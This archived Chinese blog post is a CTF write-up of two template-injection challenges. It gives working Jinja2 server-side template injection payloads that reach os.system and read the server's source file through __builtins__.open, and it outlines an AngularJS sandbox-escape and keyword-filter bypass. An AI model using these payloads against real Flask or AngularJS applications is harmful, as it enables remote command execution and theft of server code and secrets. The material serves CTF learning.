---
title: sctf中的两道模板注入
author: virusdefender
blog_name: virusdefender's blog
blog_url: https://strcpy.me/
source_url: https://strcpy.me/index.php/archives/675
published_at: '2016-02-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 2016-02-28 使用GitHub Oauth登录，然后页面上就可以显示你的GitHub头像、用户名、用户id。常见的思路都想过了，发现不行，后来看到登录页面有个隐藏的Powered by Flask，联想起最近的Jinjia2模板注入，应该是在GitHub的真实姓名的位置。
  在 <http://blog.know...
license: 版权归原作者所有
content_hash: sha256:432f76879975b2450d5cc04b7b0cf84b44b1f9a0065039cc7ddbe68b13e8e127
---

> **原文标题**：sctf中的两道模板注入
> **作者 / 博客**：virusdefender（[virusdefender's blog](https://strcpy.me/)）
> **原文链接**：<https://strcpy.me/index.php/archives/675>
> **发布日期**：2016-02-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*2016-02-28*

## FlagMan

使用GitHub Oauth登录，然后页面上就可以显示你的GitHub头像、用户名、用户id。常见的思路都想过了，发现不行，后来看到登录页面有个隐藏的`Powered by Flask`，联想起最近的Jinjia2模板注入，应该是在GitHub的真实姓名的位置。

在 <http://blog.knownsec.com/2016/02/use-python-features-to-execute-arbitrary-codes-in-jinja2-templates/> 有一个POC

```python
{% for c in [].__class__.__base__.__subclasses__() %}
{% if c.__name__ == 'catch_warnings' %}
{{ c.__init__.func_globals['linecache'].__dict__['os'].system('id') }}
{% endif %}
{% endfor %}
```

原理就是Jinjia2中可以访问空列表，然后`[].__class__.__base__`是`object`，`object`的`__subclasses__()`就是所有继承`object`的类，依次类推，找到了一个导入了os模块的，然后取出来使用。如果能找到其他模块中导入了os也行，但是没有再去找。

但是发现网站是SAE的环境，不能执行命令，就决定读取一下代码看看，flag应该在里面。

为了简短代码，不用每次去去循环获取，就循环判断下索引

```python
{% for c in [].__class__.__base__.__subclasses__() %} {% if c.__name__ == 'catch_warnings' %} {{ loop.index0 }}{% endif %} {% endfor %}
```

得到索引是59

循环查看所有的模块

```python
{% for i in range(0, 10) %} {{ [].__class__.__base__.__subclasses__()[59].__init__.func_globals['linecache'].__dict__.keys()[i] }} {% endfor %}
```

发现有`os`, `__file__`, `__builtins__`等，可以用open

但是要先知道当前文件名，所以

{% raw %}

```python
{{ [].__class__.__base__.__subclasses__()[59].__init__.func_globals['linecache'].__dict__['os'].path.realpath(__file__) }}
```

{% endraw %}

得到文件名`/data1/www/htdocs/259/4083475a59f34e34/2/ssctf.py`，然后读文件

```python
{{ [].__class__.__base__.__subclasses__()[59].__init__.func_globals['linecache'].__dict__['__builtins__'].open("/data1/www/htdocs/259/4083475a59f34e34/2/ssctf.py", "r").read() }}
```

其实上面读取文件也不需要全部的路径，直接使用`__file__`也行，一开始怕sae环境比较特殊。

这样就读了源代码，获取到了flag。

再看题目源码，发现模板内容写`{{ app.flag_man }}`就可以，虽然说和题目有点关系，flask中也经常使用app这个变量，但是一开始还是没想到。

![QQ20160229-1@2x.png](./images/01.webp)

## xss

也是紧追潮流，是再早几天的AngularJS的模板注入。那时候看着英文版不错，还自己翻译了一部分，然后就发现360也出了翻译，还是基本能看的，就放弃了。。 文章在 <http://bobao.360.cn/learning/detail/2597.html>

第一步测试，发现将`<>`替换成了下划线，过滤了一些词，比如`eval`、`onxxx`等，直接使用关键词把关键词拆开就好了，比如`evevalal`，然后过滤后拼成了原来的关键词。

AngularJS模板注入的原理要比Jinjin2的复杂些，因为注入的代码并不能执行任意动作，因为AngularJS"沙箱"的存在，所以还是通过各种替换函数，将安全的函数替换成了危险函数来做的。其实对JS不是特别熟，文章也是看的一知半解的，不多说了。

![D6FEA12A-033D-4C03-BB15-B602192DC2FE.png](./images/02.webp)

---

[#安全](https://strcpy.me/tags/%E5%AE%89%E5%85%A8/)
[#CTF](https://strcpy.me/tags/ctf/)
|
微信打赏 |
转载必须注明原文链接

![微信打赏二维码](./images/03.webp)

## 欢迎评论

昵称

邮箱

评论内容

提交
